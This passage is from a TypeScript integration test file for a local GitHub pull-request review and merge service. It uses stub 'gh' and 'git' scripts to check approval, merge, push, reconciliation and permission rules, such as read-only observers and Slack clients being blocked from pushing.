          await post({
            ...request,
            action: { ...feedback, headSha: "f".repeat(40) },
          })
        ).status,
      ).toBe(403);
      const sent = await post(request);
      expect(sent.status, JSON.stringify(sent.body)).toBe(200);
      expect((await post(request)).body).toEqual(sent.body);
      for (let n = 0; n < 60; n++) {
        await wait(50);
        d = await get(pathToCard);
        if (
          d.executions.length === 2 &&
          d.issue.attention?.kind === "review-ready"
        )
          break;
      }
      expect(d.executions).toHaveLength(2);
      expect((await post({ ...request, commandId: randomUUID() })).status).toBe(
        409,
      );
      const stdin = fs.readFileSync(path.join(tmp.root, "pi-input"), "utf8");
      expect(stdin).toContain("Check optional callers");
      expect(stdin).toContain("One finding");
      expect(stdin).toContain("+ example");
      const argv = fs.readFileSync(path.join(tmp.root, "pi.log"), "utf8");
      expect(argv).not.toContain("Check optional callers");
      expect(argv.match(/--no-session/g)).toHaveLength(2);
    }
    expect(fs.readFileSync(path.join(tmp.root, "gh.log"), "utf8")).not.toMatch(
      /merge|review/,
    );
  },
  15000,
);

it("reports an approval before a policy refusal, and reconciles a lost reply without another GitHub write", async () => {
  const url = "https://github.com/example/demo/pull/91",
    headSha = "a".repeat(40);
  const issueId = seed(dir, {
    title: "Approval",
    metadata: {
      pwui_source_url: url,
      pwui_review_queue: "1",
      pwui_review_state: "done",
      workgraphd_review_head: headSha,
    },
  });
  const file = (name: string) => path.join(tmp.root, name);
  const pr = (overrides = {}) =>
    fs.writeFileSync(
      file("result.json"),
      JSON.stringify({
        url,
        headRefOid: headSha,
        state: "OPEN",
        isDraft: false,
        reviewDecision: "REVIEW_REQUIRED",
        ...overrides,
      }),
    );
  pr();
  const refusal =
    "Pull request example/demo#91 is not mergeable: the base branch policy prohibits the merge.";
  fs.writeFileSync(
    file("gh"),
    [
      "#!/bin/sh",
      "cd '" + tmp.root + "'",
      'case "$1 $2" in',
      ' "pr view") cat result.json ;;',
      ' "repo view") echo \'{"squashMergeAllowed":true}\' ;;',
      ' "api repos/example/demo/pulls/91/reviews") echo approval >> mutations ;;',
      " \"pr merge\") echo merge >> mutations; if [ -f lost ]; then echo 'Connection lost' >&2; else echo '" +
        refusal +
        "' >&2; fi; exit 1 ;;",
      " *) exit 1 ;;",
      "esac",
    ].join("\n"),
  );
  await up(true, { PWUI_GH_POLL_MS: "0" });
  const card = async () =>
    (await get("/work?include=all")).issues.find(
      (i: any) => i.target.issueId === issueId,
    );
  const merge = async () =>
    post({
      hostId,
      commandId: randomUUID(),
      action: {
        kind: "merge",
        target: (await card()).target,
        headSha,
        confirmed: true,
      },
    });
  const refused = await merge();
  expect(refused.body.receipt?.state, JSON.stringify(refused.body)).toBe(
    "partial",
  );
  expect(refused.body.receipt.summary).toMatch(
    /Approved on GitHub.*base branch policy/,
  );
  expect(refused.body.receipt.results[0].outcome).toBe("approved");
  expect((await get("/work")).notices).toEqual([]);
  pr({ reviewDecision: "APPROVED" });
  fs.writeFileSync(file("lost"), "");
  const lost = await merge();
  const receipt = lost.body.receipt;
  expect(receipt.state).toBe("unknown");
  const receiptId = receipt.commandId;
  expect(receipt.mergeTarget).toEqual({
    projectId: "demo",
    issueId,
    url,
    headSha,
  });
  const snapshot = await get("/work");
  check("Snapshot", snapshot);
  expect(snapshot.notices).toHaveLength(1);
  expect(snapshot.notices[0]).toMatchObject({
    noticeId: receiptId,
    canReconcile: true,
    projectId: "demo",
  });
  expect(snapshot.notices[0].summary).toContain("Connection lost");
  const reconcile = () => ({
    hostId,
    commandId: randomUUID(),
    action: { kind: "reconcile", receiptId },
  });
  expect((await post(reconcile())).status).toBe(409);
  pr({
    state: "MERGED",
    mergedAt: new Date().toISOString(),
    headRefOid: "c".repeat(40),
  });
  expect((await post(reconcile())).status).toBe(409);
  expect((await get("/work")).notices).toHaveLength(1);
  pr({ state: "MERGED", mergedAt: new Date().toISOString() });
  const req = reconcile(),
    reply = await post(req);
  expect(reply.status, JSON.stringify(reply.body)).toBe(200);
  expect(reply.body.summary).toContain("example/demo#91 · merged");
  expect(await post(req)).toEqual(reply);
  expect((await post(reconcile())).status).toBe(409);
  expect((await get("/work")).notices).toEqual([]);
  expect((await card()).pullRequest.state).toBe("MERGED");
  const saved = await get("/commands/" + receiptId);
  check("Receipt", saved);
  expect(saved).toMatchObject(receipt);
  expect(saved.resolution).toContain(headSha);
  expect(fs.readFileSync(file("mutations"), "utf8").trim().split("\n")).toEqual(
    ["approval", "merge", "merge"],
  );
}, 15000);

it("refreshes only linked PRs, detects a changed head and keeps repeated observations quiet", async () => {
  const url = "https://github.com/example/demo/pull/91";
  const original = "a".repeat(40),
    changed = "b".repeat(40);
  const reviewed = seed(dir, {
    title: "Private review",
    metadata: {
      pwui_source_url: url,
      pwui_review_queue: "1",
      pwui_review_state: "done",
      workgraphd_review_head: original,
    },
  });
  const file = (name: string) => path.join(tmp.root, name);
  const write = (overrides = {}) =>
    fs.writeFileSync(
      file("pr.json"),
      JSON.stringify({
        url,
        headRefOid: original,
        state: "OPEN",
        isDraft: false,
        reviewDecision: "REVIEW_REQUIRED",
        mergeStateStatus: "BLOCKED",
        statusCheckRollup: [{ __typename: "StatusContext", state: "SUCCESS" }],
        comments: 1,
        reviews: 0,
        ...overrides,
      }),
    );
  write();
  fs.writeFileSync(
    file("gh"),
    `#!/bin/sh
cd "${tmp.root}"
echo "$1 $2 $3" >> operations
test "$1 $2 $3" = "pr view ${url}" || exit 1
cat pr.json
`,
  );
  await up(true, { PWUI_GH_POLL_MS: "600000" });
  const refresh = async (body = { hostId }) =>
    fetch(base + "/pull-requests/refresh", {
      method: "POST",
      headers,
      body: JSON.stringify(body),
    });
  expect((await refresh({ hostId: "elsewhere" })).status).toBe(400);
  const current = async () => {
    const response = await refresh();
    expect(response.status).toBe(200);
    const snapshot = (await response.json()) as any;
    return snapshot.issues.find((c: any) => c.target.issueId === reviewed);
  };
  const one = await current();
  expect(one.actions).toContain("merge");
  expect(one.pullRequest).toMatchObject({
    headSha: original,
    githubHead: original,
    checks: "passing",
  });
  const before = await get("/brief");
  expect((await current()).target).toEqual(one.target);
  expect((await get("/brief")).cursor).toEqual(before.cursor);
  write({
    headRefOid: changed,
    reviewDecision: "CHANGES_REQUESTED",
    statusCheckRollup: [{ __typename: "StatusContext", state: "FAILURE" }],
    comments: 2,
    reviews: 1,
  });
  const two = await current();
  expect(two.pullRequest).toMatchObject({
    headSha: original,
    githubHead: changed,
    changed: true,
    checks: "failing",
    checksFailed: 1,
  });
  expect(two.target.version).not.toBe(one.target.version);
  expect(two.actions).not.toContain("merge");
  expect(two.actions).toContain("review-again");
  const after = await get("/brief");
  const updates = after.updates.find(
    (row: any) => row.issueId === reviewed,
  ).changes;
  expect(updates.map((c: any) => c.kind)).toEqual(
    expect.arrayContaining(["github", "new-head", "discussion"]),
  );
  expect(updates.find((c: any) => c.kind === "github").summary).toContain(
    "changes requested",
  );
  expect((await current()).target).toEqual(two.target);
  expect((await get("/brief")).cursor).toEqual(after.cursor);
  expect(
    new Set(fs.readFileSync(file("operations"), "utf8").trim().split("\n")),
  ).toEqual(new Set(["pr view " + url]));
  expect(fs.existsSync(file("spawned"))).toBe(false);
});

it("limits Rex approval and squash merge to a confirmed, current review with passing checks", async () => {
  const url = "https://github.com/example/demo/pull/91";
  const head = "a".repeat(40);
  const card = (link: string, state = "done") =>
    seed(dir, {
      title: "Review",
      metadata: {
        pwui_source_url: link,
        pwui_review_queue: "1",
        pwui_review_state: state,
        workgraphd_review_head: head,
      },
    });
  const reviewed = card(url),
    other = card(url + "1"),
    running = card(url, "running");
  const pr = {
    url,
    headRefOid: head,
    state: "OPEN",
    isDraft: false,
    reviewDecision: "REVIEW_REQUIRED",
    mergeStateStatus: "BLOCKED",
    statusCheckRollup: [
      {
        __typename: "CheckRun",
        name: "types",
        status: "COMPLETED",
        conclusion: "SUCCESS",
      },
      { __typename: "StatusContext", state: "SUCCESS" },
    ],
  };
  const file = (name: string) => path.join(tmp.root, name);
  const write = (fields: object) =>
    fs.writeFileSync(file("pr.json"), JSON.stringify({ ...pr, ...fields }));
  fs.writeFileSync(
    file("gh"),
    `#!/bin/sh
cd "${tmp.root}"
case "$1 $2" in
  "pr view") cat pr.json ;;
  "repo view") echo '{"squashMergeAllowed":true,"viewerDefaultMergeMethod":"MERGE"}' ;;
  "api repos/example/demo/pulls/91/reviews")
    echo "$*" >> writes
    cp after.json pr.json
    echo '{}' ;;
  "api repos/example/demo/pulls/91/merge")
    echo "$*" >> writes
    echo '${JSON.stringify({ ...pr, state: "MERGED", mergedAt: new Date().toISOString() })}' > pr.json
    echo '{"merged":true}' ;;
  *) exit 1 ;;
esac
`,
  );
  await up(true, {
    WORKGRAPHD_REVIEW_URL: url,
    WORKGRAPHD_REVIEW_HEAD: head,
    WORKGRAPHD_REVIEW_MERGE: "1",
    WORKGRAPH_STORE: "repo",
  });
  expect((await get("/meta")).commands).toEqual([
    "review",
    "review-again",
    "merge",
  ]);
  const issue = async (id: string) =>
    (await get("/projects/demo/issues/" + id)).issue;
  const { actions, target } = await issue(reviewed);
  expect(actions).toContain("merge");
  const merge = { kind: "merge", target, headSha: head, confirmed: true };
  const send = (fields = {}) =>
    post({ hostId, commandId: randomUUID(), action: { ...merge, ...fields } });
  expect((await send({ confirmed: false })).status).toBe(400);
  expect((await send({ headSha: "b".repeat(40) })).status).toBe(403);
  expect(
    (await send({ target: { ...target, version: "changed" } })).status,
  ).toBe(409);
  for (const id of [other, running]) {
    const invalid = await issue(id);
    expect(invalid.actions).not.toContain("merge");
    expect((await send({ target: invalid.target })).status).toBe(409);
  }
  for (const invalid of [
    { headRefOid: "b".repeat(40) },
    { isDraft: true },
    { statusCheckRollup: [] },
    {
      statusCheckRollup: [
        { ...pr.statusCheckRollup[0], conclusion: "FAILURE" },
      ],
    },
    { statusCheckRollup: [{ __typename: "StatusContext", state: "PENDING" }] },
  ]) {
    write(invalid);
    const refusal = await send();
    expect(refusal.body.receipt.state, JSON.stringify(refusal.body)).toBe(
      "rejected",
    );
  }
  expect(fs.existsSync(file("writes"))).toBe(false);
  write({});
  fs.writeFileSync(
    file("after.json"),
    JSON.stringify({ ...pr, headRefOid: "b".repeat(40) }),
  );
  const changed = await send();
  expect(changed.body.receipt.state).toBe("partial");
  expect(changed.body.message).toContain("Approved on GitHub");
  const writes = () =>
    fs.readFileSync(file("writes"), "utf8").trim().split("\n");
  expect(writes()).toHaveLength(1);
  expect(writes()[0]).toContain("event=APPROVE -f commit_id=" + head);
  write({ reviewDecision: "APPROVED", mergeStateStatus: "CLEAN" });
  const request = { hostId, commandId: randomUUID(), action: merge };
  const done = await post(request);
  expect(done.body.summary, JSON.stringify(done.body)).toBe("merged");
  expect(await post(request)).toEqual(done);
  expect(writes()).toHaveLength(2);
  expect(writes()[1]).toContain(
    "--method PUT -f sha=" + head + " -f merge_method=squash",
  );
  expect((await issue(reviewed)).actions).toEqual([]);
  expect((await issue(reviewed)).pullRequest.state).toBe("MERGED");
}, 15000);

it("keeps each public block once and respects project metadata-only history", () => {
  const j = new Journal(":memory:", () => {}, new Set(["limited"])),
    o = new Observer(j);
  const x = {
    issueId: id,
    workflowRunId: "r",
    executionId: "e",
    role: "reviewer",
    message: {
      role: "assistant",
      content: [
        { type: "text", text: "Details" },
        {
          type: "toolCall",
          name: "read",
          id: "c1",
          arguments: { path: "/example" },
        },
      ],
    },
  };
  for (const p of ["limited", "full"]) {
    o.child(p, x);
    o.child(p, x);
    const trace = j.page(hash(p, id, "r", "e"), 0, 10);
    expect(trace.events.map((e) => e.summary)).toEqual(
      p === "limited"
        ? ["Metadata only", "Metadata only"]
        : ["Details", "/example"],
    );
  }
  j.close();
});

describe("daily operation", () => {
  const submit = (action: object, commandId = randomUUID()) =>
    post({ hostId, commandId, action });
  function checkout() {
    const root = tmp.repo("new repo");
    execFileSync("git", ["init", "-q"], { cwd: root });
    execFileSync(
      "git",
      ["remote", "add", "origin", "git@github.com:example/new.git"],
      { cwd: root },
    );
    return root;
  }
  it("changes the live registry once, fences stale and busy removals and preserves files", async () => {
    const root = checkout(),
      marker = path.join(root, "keep");
    fs.writeFileSync(marker, "mine");
    const add = { kind: "project-add", path: root };
    await up(true);
    const key = randomUUID();
    const accepted = await submit(add, key);
    expect(accepted.status).toBe(200);
    check("Receipt", accepted.body);
    expect(await submit(add, key)).toEqual(accepted);
    expect((await submit(add)).status).toBe(409);
    expect((await submit({ ...add, path: tmp.repo("invalid") })).status).toBe(
      400,
    );
    expect((await submit({ ...add, path: process.cwd() })).status).toBe(403);
    const { projects } = await get("/work");
    expect(projects).toHaveLength(2);
    const fresh = projects.find((p: any) => p.name === "new repo");
    expect(fresh.githubRepository).toBe("example/new");
    const remove = ({ projectId, version }: any) => ({
      kind: "project-remove",
      projectId,
      version,
      confirmed: true,
    });
    const action = remove(fresh);
    expect((await submit({ ...action, confirmed: false })).status).toBe(400);
    expect((await submit({ ...action, version: "stale" })).status).toBe(409);
    expect(
      (await submit(remove(projects.find((p: any) => p.projectId === "demo"))))
        .status,
    ).toBe(409);
    expect((await submit(action)).status).toBe(200);
    expect(fs.readFileSync(marker, "utf8")).toBe("mine");
    expect((await get("/work")).projects).toHaveLength(1);
    expect((await submit(add)).status).toBe(200);
    expect((await submit(action)).status).toBe(409);
    await stop();
    await up(true);
    expect((await get("/work")).projects).toHaveLength(2);
  });
  it("filters search results by exact origin, returns partial failures and never imports", async () => {
    const root = checkout();
    const gh = path.join(tmp.root, "gh");
    fs.writeFileSync(
      gh,
      `#!/bin/sh
if [ "$1" = search ]; then
  case "$2:$3" in
    prs:--review-requested=@me) echo '[{"url":"https://github.com/EXAMPLE/new/pull/3","title":"Review"},{"url":"https://github.com/example/other/pull/2","title":"Other"}]'; exit 0 ;;
    issues:--assignee=@me) echo '[{"url":"https://github.com/example/new/issues/7","title":"Assigned"},{"url":"https://github.com/example/new/pull/4","title":"Wrong kind"}]'; exit 0 ;;
  esac
fi
exit 1
`,
    );
    await up(true);
    await submit({ kind: "project-add", path: root });
    const before = await get("/work");
    const found = await get("/discover");
    check("Discovery", found);
    expect(found.items.map((x: any) => x.title)).toEqual([
      "Review",
      "Assigned",
    ]);
    expect((await get("/discover?kind=reviews")).items).toHaveLength(1);
    expect((await get("/discover?kind=assigned")).items[0].title).toBe(
      "Assigned",
    );
    expect((await get("/discover?kind=bad")).code).toBe("invalid_request");
    fs.writeFileSync(
      gh,
      fs.readFileSync(gh, "utf8").replace("issues:--assignee=@me", "missing"),
    );
    expect((await get("/discover")).warnings[0]).toContain("assigned");
    expect((await get("/discover?kind=assigned")).code).toBe("unavailable");
    expect((await get("/work")).issues).toEqual(before.issues);
    expect((await get("/meta")).slackLastSeen).toBeUndefined();
    await fetch(base + "/work", {
      headers: { ...headers, "x-workgraph-client": "slack" },
    });
    expect((await get("/meta")).slackLastSeen).toBeTruthy();
  });
  it("keeps Slack reactions out of GitHub publication and push grants", async () => {
    await up(true);
    headers["X-Workgraph-Client"] = "slack";
    for (const action of [
      { kind: "follow-up", instructions: "please fix and push" },
      { kind: "follow-up", instructions: "commit and push" },
      { kind: "answer", instructions: "push" },
      { kind: "merge" },
      { kind: "deliver" },
    ]) {
      const reply = await submit(action);
      expect(reply.status).toBe(403);
      expect(reply.body.message).toContain(
        "local work and private reviews only",
      );
    }
    const result = await submit({
      kind: "follow-up",
      instructions: "fix this locally",
    });
    expect(result.status).toBe(400); // delegated to the normal target validator
  });
  it("keeps observers read only", async () => {
    await up();
    expect((await submit({ kind: "project-add", path: dir })).status).toBe(403);
    expect((await get("/discover")).code).toBe("forbidden");
    expect(fs.existsSync(path.join(tmp.root, "spawned"))).toBe(false);
  });
});

function committed(repo: string) {
  const git = (...args: string[]) =>
    execFileSync("git", ["-C", repo, ...args], {
      env: {
        ...process.env,
        GIT_CONFIG_GLOBAL: "/dev/null",
        GIT_CONFIG_NOSYSTEM: "1",
        GIT_ALLOW_PROTOCOL: "file",
      },
      encoding: "utf8",
      stdio: ["ignore", "pipe", "pipe"],
    }).trimEnd();
  fs.mkdirSync(repo, { recursive: true });
  git("init", "-q", "-b", "main");
  git("config", "user.name", "Example");
  git("config", "user.email", "dev@example.com");
  fs.writeFileSync(path.join(repo, "notes.txt"), "original\n");
  git("add", "notes.txt");
  git("commit", "-qm", "Base");
  return git;
}

// These suites start full service processes and exercise real local Git
// remotes or multiple staggered starts in one test.
describe("manual delivery", { timeout: 15_000 }, () => {
  // Real Git objects and a bare, file-only remote. The two network commands
  // are redirected only in this test host. GitHub never receives a request.
  async function result(fail = false, linked = false) {
    const git = committed(dir);
    const bare = path.join(tmp.root, "remote");
    git("init", "--bare", "-q", bare);
    git("push", "-q", bare, "main");
    if (linked) {
      git("--git-dir=" + bare, "symbolic-ref", "HEAD", "refs/heads/main");
      git("push", "-q", bare, "main:refs/heads/pr-7");
    }
    git("remote", "add", "origin", "https://github.com/example/demo.git");
    const baseCommit = git("rev-parse", "HEAD"),
      baseTree = git("rev-parse", "HEAD^{tree}");
    fs.writeFileSync(path.join(dir, "notes.txt"), "reviewed\n");
    git("add", "notes.txt");
    const tree = git("write-tree");
    fs.writeFileSync(path.join(dir, "notes.txt"), "private draft\n");
    git("add", "notes.txt");
    const metadata = {
      workgraph_lifecycle_version: 1,
      workgraph_phase: "accepted",
      workgraph_delivery: "manual",
      workgraph_workflow_run_id: "run1",
      workgraph_workflow_class: "reviewed",
      workgraph_base_commit: baseCommit,
      workgraph_base_tree: baseTree,
      workgraph_result_tree: tree,
      workgraph_accepted_tree: tree,
      workgraph_last_verdict: "pass",
      ...(linked
        ? {
            workgraph_followup_pr_url: "https://github.com/example/demo/pull/7",
            workgraphd_review_head: baseCommit,
          }
        : {}),
    };
    const change = seed(dir, {
      status: "closed",
      title: "Edit notes",
      metadata,
    });
    const proof = {
      workflowRunId: "run1",
      baseTree,
      tree,
      verdict: { executionId: "review1" },
      check: "passed",
      gates: { "tree-binding": "pass", check: "pass", review: "pass" },
    };
    const stamp = (p: any) =>
      addComment(dir, change, "workgraph-proof stamp " + JSON.stringify(p));
    stamp(proof);
    const legacy = seed(dir, {
      status: "closed",
      title: "Already done",
      metadata: { ...metadata, workgraph_delivery: "" },
    });
    if (linked) {
      fs.writeFileSync(
        path.join(tmp.root, "pull-requests.json"),
        JSON.stringify({
          pullRequests: [
            {
              url: "https://github.com/example/demo/pull/7",
              state: "OPEN",
              checkedAt: new Date().toISOString(),
              githubHead: baseCommit,
            },
          ],
        }),
      );
    }
    const log = path.join(tmp.root, "operations");
    const binary = execFileSync("sh", ["-c", "command -v git"], {
      encoding: "utf8",
    }).trim();
    fs.writeFileSync(
      path.join(tmp.root, "git"),
      `#!/usr/bin/env node
const fs=require('fs'), cp=require('child_process');
let args=process.argv.slice(2);
if(["ls-remote","push"].includes(args[0])){
  fs.appendFileSync(${JSON.stringify(log)},args[0]+"\\n");
  args=args.map(x=>x==="https://github.com/example/demo.git"?${JSON.stringify(bare)}:x);
}
process.exit(cp.spawnSync(${JSON.stringify(binary)},args,{stdio:"inherit"}).status??1);
`,
      { mode: 0o700 },
    );
    fs.writeFileSync(
      path.join(tmp.root, "gh"),
      `#!/usr/bin/env node
const fs=require('fs'), cp=require('child_process');
if(process.argv[2]==="pr"&&process.argv[3]==="view"&&${linked}){
  const pr={url:"https://github.com/example/demo/pull/7",state:"OPEN",headRepositoryOwner:{login:"example"},headRepository:{name:"demo"},headRefName:"pr-7",headRefOid:${JSON.stringify(baseCommit)},baseRefName:"main",baseRefOid:${JSON.stringify(baseCommit)}};
  const overrides=${JSON.stringify(path.join(tmp.root, "head.json"))};
  console.log(JSON.stringify({...pr,...(fs.existsSync(overrides)?JSON.parse(fs.readFileSync(overrides)):{} )}));process.exit(0);
}
if(process.argv[2]!=="api")process.exit(1);
fs.appendFileSync(${JSON.stringify(log)},"gh\\n");
if(!process.argv.includes("POST") || !process.argv.includes("repos/example/demo/pulls") || !process.argv.includes("base=main") || ${fail})process.exit(1);
const ref=process.argv.find(a=>a.startsWith("head=")).slice(5);
const sha=cp.execFileSync(${JSON.stringify(binary)},["-C",${JSON.stringify(bare)},"rev-parse",ref],{encoding:"utf8"}).trim();
console.log(JSON.stringify({html_url:"https://github.com/example/demo/pull/7",head:{ref,sha},base:{ref:"main"}}));
`,
      { mode: 0o700 },
    );
    await up(true, {
      PWUI_TRIAGE: "0",
      GIT_ALLOW_PROTOCOL: "file",
      GIT_CONFIG_GLOBAL: "/dev/null",
      GIT_CONFIG_NOSYSTEM: "1",
    });
    const pathFor = "/projects/demo/issues/" + change;
    const calls = () =>
      fs.existsSync(log) ? fs.readFileSync(log, "utf8").trim().split("\n") : [];
    return { git, bare, change, legacy, pathFor, stamp, proof, calls };
  }
  const submit = (action: object, commandId = randomUUID()) =>
    post({ hostId, commandId, action });
  it.each(["manual", "queued", "moved"])(
    "publishes a private review edit only from its verified tree (%s)",
    async (mode) => {
      const { git, bare, change, calls } = await result(false, true);
      const url = "https://github.com/example/demo/pull/7";
      const head = git("rev-parse", "HEAD");
      const state = path.join(tmp.root, "state");
      const route = "/projects/tasks/issues/";
      const env = {
        GIT_ALLOW_PROTOCOL: "file",
        GIT_CONFIG_GLOBAL: "/dev/null",
        GIT_CONFIG_NOSYSTEM: "1",
      };
      await stop();
      const st = fs.statSync(dir);
      const review = {
        id: "t-review12345",
        state: "delivered",
        revision: 1,
        closed: false,
        review: {
          url,
          headSha: head,
          subscription: "demo",
          context: { kind: "head", commit: head },
        },
        plan: {
          kind: "run",
          mode: "inspect",
          paths: [dir],
          description: "Review " + url,
          workspaceVersion: hash(
            [[dir, st.dev, st.ino, "example/demo", "demo"]],
            "inspect",
          ),
        },
        turns: [
          {
            run: "original",
            at: new Date().toISOString(),
            input: "Review " + url,
            output: "Edit notes",
          },
        ],
      };
      let journal = new Journal(path.join(state, "state.db"), () => {});
      journal.db
        .prepare("INSERT INTO host_tasks VALUES (?,?)")
        .run(review.id, JSON.stringify(review));
      journal.close();
      await up(true, env);
      const reviewTarget = (await get(route + review.id)).issue.target;
      const preview = (await fetch(base + "/task-plans", {
        headers,
        method: "POST",
        body: JSON.stringify({
          hostId,
          reviewTarget,
          description: "ok make the edits",
        }),
      }).then((r) => r.json())) as any;
      expect(preview.choices, JSON.stringify(preview)).toHaveLength(1);
      const { action } = preview.choices[0];
      expect(action.pushReviewedHead).toBeUndefined();
      headers["X-Workgraph-Client"] = "slack";
      expect((await submit({ ...action, pushReviewedHead: head })).status).toBe(
        403,
      );
      delete headers["X-Workgraph-Client"];
      expect(
        (await submit({ ...action, pushReviewedHead: "f".repeat(40) })).status,
      ).toBe(409);
      const commandId = randomUUID();
      const start = await submit(
        mode === "manual" ? action : { ...action, pushReviewedHead: head },
        commandId,
      );
      expect(start.status, JSON.stringify(start.body)).toBe(200);
      const id = start.body.results[0].issueId;
      expect(start.body.pushTarget?.headSha).toBe(
        mode === "manual" ? undefined : head,
      );
      expect(calls()).toEqual([]);
      await vi.waitFor(
        async () => {
          const { issue } = await get(route + id);
          expect(issue.task.state, JSON.stringify(issue)).toBe("decision");
          if (mode !== "manual")
            expect(issue.pushStatus).toContain("Edits queued");
        },
        { timeout: 5000 },
      );
      await stop();
      // Stand in for the offline worker with a saved, passing proof. Keep
      // the grant, plan and target that the real operator command created.
      const cwd = path.join(state, "tasks", id, "checkout");
      fs.rmSync(cwd, { recursive: true, force: true });
      fs.cpSync(dir, cwd, { recursive: true });
      journal = new Journal(path.join(state, "state.db"), () => {});
      journal.db
        .prepare(
          "UPDATE host_tasks SET body=json_set(body, '$.state','verified','$.local.issueId',?) WHERE id=?",
        )
        .run(change, id);
      journal.close();
      if (mode === "moved")
        fs.writeFileSync(
          path.join(tmp.root, "head.json"),
          JSON.stringify({ headRefOid: "e".repeat(40) }),
        );
      await up(true, env);
      if (mode === "manual") {
        const { issue } = await get(route + id);
        expect(issue.pushStatus).toBeUndefined();
        const push = {
          kind: "follow-up",
          target: issue.target,
          instructions: "push",
        };
        headers["X-Workgraph-Client"] = "slack";
        expect((await submit(push)).status).toBe(403);
        delete headers["X-Workgraph-Client"];
        expect(calls()).toEqual([]);
        const pushed = await submit(push);
        expect(pushed.status, JSON.stringify(pushed.body)).toBe(200);
        expect((await submit(push)).status).toBe(409);
      } else {
        await vi.waitFor(
          async () => {
            const r = await get("/commands/" + commandId);
            expect(
              r.state === "rejected" || r.summary.startsWith("Pushed "),
            ).toBe(true);
          },
          { timeout: 5000 },
        );
      }
      const { issue } = await get(route + id);
      if (mode === "moved") {
        expect(issue.task.state).toBe("verified");
        expect(issue.pushStatus).toContain("changed");
        expect(issue.attention.kind).toBe("escalated");
        expect(calls()).toEqual([]);
      } else {
        expect(issue.task.state, JSON.stringify(issue)).toBe("delivered");
        expect(issue.pullRequest.url).toBe(url);
        expect((await get(route + id + "/diff")).diff).toContain("+reviewed");
        expect(git("--git-dir=" + bare, "show", "pr-7:notes.txt")).toBe(
          "reviewed",
        );
        expect(git("--git-dir=" + bare, "rev-parse", "pr-7^")).toBe(head);
        expect(calls()).toEqual(["ls-remote", "push"]);
      }
    },
  );

  it(
    "starts a direct PR task from the PR head and pushes the verified tree to the PR branch",
    {
      timeout: 30_000,
    },
    async () => {
      const { git, bare, change, calls } = await result(false, true);
      const url = "https://github.com/example/demo/pull/7";
      const head = git("rev-parse", "HEAD");
      const state = path.join(tmp.root, "state");
      const route = "/projects/tasks/issues/";
      const env = {
        GIT_ALLOW_PROTOCOL: "file",
        GIT_CONFIG_GLOBAL: "/dev/null",
        GIT_CONFIG_NOSYSTEM: "1",
      };
      // An unsubscribed checkout of the same repository. It sits on a feature
      // branch, one commit away from the PR head.
      const other = path.join(tmp.root, "other");
      execFileSync("git", ["clone", "-q", dir, other]);
      const local = (...args: string[]) =>
        execFileSync("git", ["-C", other, ...args], {
          env: { ...process.env, ...env },
          encoding: "utf8",
        }).trimEnd();
      local(
        "remote",
        "set-url",
        "origin",
        "https://github.com/example/demo.git",
      );
      local("config", "user.name", "Example");
      local("config", "user.email", "dev@example.com");
      local("checkout", "-q", "-b", "feature");
      fs.writeFileSync(path.join(other, "feature.txt"), "not in the PR\n");
      local("add", "feature.txt");
      local("commit", "-qm", "Feature work");
      const feature = local("rev-parse", "HEAD");
      expect(feature).not.toBe(head);

      const description = "fix the lint errors on " + url;
      const preview = async (text: string) =>
        (
          (await fetch(base + "/task-plans", {
            headers,
            method: "POST",
            body: JSON.stringify({ hostId, description: text, paths: [other] }),
          }).then((r) => r.json())) as any
        ).choices[0];
      // A link that is a reference only keeps the usual base.
      for (const text of [
        "fix the same bug as " + url + " in the parser",
        "add a test like the one from " + url,
      ])
        expect((await preview(text)).label).toContain(
          "feature @ " + feature.slice(0, 8),
        );
      for (const text of [
        "fix lint/CI issues here " + url,
        "fix the lint and format errors on " + url,
        "address the review comments on " + url,
        "get " + url + " green",
      ])
        expect((await preview(text)).label).toBe(
          "One-off workflow · head of PR #7 · review locally · push to the PR by request",
        );
      const { action } = await preview(description);
      expect(action.baseCommit).toBe(feature);

      // The host cannot push to a fork, and a fork can hold code from any person.
      const overrides = path.join(tmp.root, "head.json");
      fs.writeFileSync(
        overrides,
        JSON.stringify({ headRepositoryOwner: { login: "stranger" } }),
      );
      const fork = await submit(action);
      expect(fork.status).toBe(409);
      expect(fork.body.summary ?? JSON.stringify(fork.body)).toContain("fork");
      fs.rmSync(overrides);

      const start = await submit(action);
      expect(start.status, JSON.stringify(start.body)).toBe(200);
      expect(start.body.summary).toContain(
        "from the head of " + url + " at " + head.slice(0, 8),
      );
      const id = start.body.results[0].issueId;
      await vi.waitFor(
        async () =>
          expect((await get(route + id)).issue.task.state).toBe("decision"),
        { timeout: 5000 },
      );
      const waiting = await get(route + id);
      expect(waiting.issue.task.editSource).toEqual({ headSha: head });
      expect(waiting.issue.pullRequest.url).toBe(url);
      expect(waiting.issue.actions).not.toContain("deliver");
      // The private checkout is at the PR head. The operator's checkout did
      // not move.
      expect(
        execFileSync("git", ["-C", waiting.workspace, "rev-parse", "HEAD"], {
          encoding: "utf8",
        }).trim(),
      ).toBe(head);
      expect(local("rev-parse", "HEAD")).toBe(feature);
      expect(local("symbolic-ref", "--short", "HEAD")).toBe("feature");
      // `auto` asks for the tests of a review edit. This task has a draft.
      expect(
        (
          await submit({
            kind: "answer",
            target: waiting.issue.target,
            decisionId: waiting.issue.attention.decisionId,
            instructions: "/check auto",
          })
        ).status,
      ).toBe(400);
      expect(calls()).toEqual([]);

      await stop();
      // Stand in for the offline worker with a saved, passing proof.
      const cwd = path.join(state, "tasks", id, "checkout");
      fs.rmSync(cwd, { recursive: true, force: true });
      fs.cpSync(dir, cwd, { recursive: true });
      const journal = new Journal(path.join(state, "state.db"), () => {});
      journal.db
        .prepare(
          "UPDATE host_tasks SET body=json_set(body, '$.state','verified','$.local.issueId',?) WHERE id=?",
        )
        .run(change, id);
      journal.close();
      await up(true, env);
      const { issue } = await get(route + id);
      const push = {
        kind: "follow-up",
        target: issue.target,
        instructions: "push",
      };
      const pushed = await submit(push);
      expect(pushed.status, JSON.stringify(pushed.body)).toBe(200);
      expect((await get(route + id)).issue.task.state).toBe("delivered");
      expect(git("--git-dir=" + bare, "show", "pr-7:notes.txt")).toBe(
        "reviewed",
      );
      expect(git("--git-dir=" + bare, "rev-parse", "pr-7^")).toBe(head);
      expect(git("--git-dir=" + bare, "log", "-1", "--format=%s", "pr-7")).toBe(
        "Fix the lint errors on #7",
      );
      expect(calls()).toEqual(["ls-remote", "push"]);
      expect(local("rev-parse", "HEAD")).toBe(feature);
    },
  );

  it("shows only the verified diff of an archived task and keeps delivery disabled", async () => {
    const { git, change, calls } = await result();
    const baseCommit = git("rev-parse", "HEAD");
    const taskId = "t-bbbbbbbbbbb";
